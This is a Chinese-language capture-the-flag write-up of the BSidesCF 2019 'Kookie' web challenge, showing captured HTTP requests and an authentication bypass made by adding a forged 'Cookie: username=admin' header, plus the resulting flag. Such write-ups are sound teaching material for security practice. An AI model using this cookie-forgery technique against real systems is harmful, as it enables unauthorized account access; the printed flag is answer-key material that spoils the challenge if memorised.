# [BSidesCF 2019]Kookie

【web】

考点：**认证绕过漏洞**

解题过程：

1.打开网址，发现给了提示：

```
								Can you log in?
Log in as admin!
We found the account cookie / monster
Enter your password below!
```

<img src="./1.png" alt="1" style="zoom:75%;" />

输入错误则提示：

```
Log in as admin!
We found the account cookie / monster
Invalid username or password!
```

<img src="./2.png" alt="2" style="zoom:75%;" />

抓个包：

```
GET /?action=login&username=admin&password=1 HTTP/1.1
Host: ebb20bd8b3bb956f04118474.http-ctf2.dasctf.com
Accept-Language: zh-CN,zh;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://ebb20bd8b3bb956f04118474.http-ctf2.dasctf.com/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Content-Length: 12

```

添加payload：

```
GET /?action=login&username=admin&password=1 HTTP/1.1
Host: ebb20bd8b3bb956f04118474.http-ctf2.dasctf.com
Accept-Language: zh-CN,zh;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0.0.0 Safari/537.36
Cookie:username=admin
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://ebb20bd8b3bb956f04118474.http-ctf2.dasctf.com/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Content-Length: 0

```

<img src="./3.png" alt="3" style="zoom:75%;" />

flag：**CTF2{4d3b0c42-b8c5-4de5-8f4e-be209407db37}**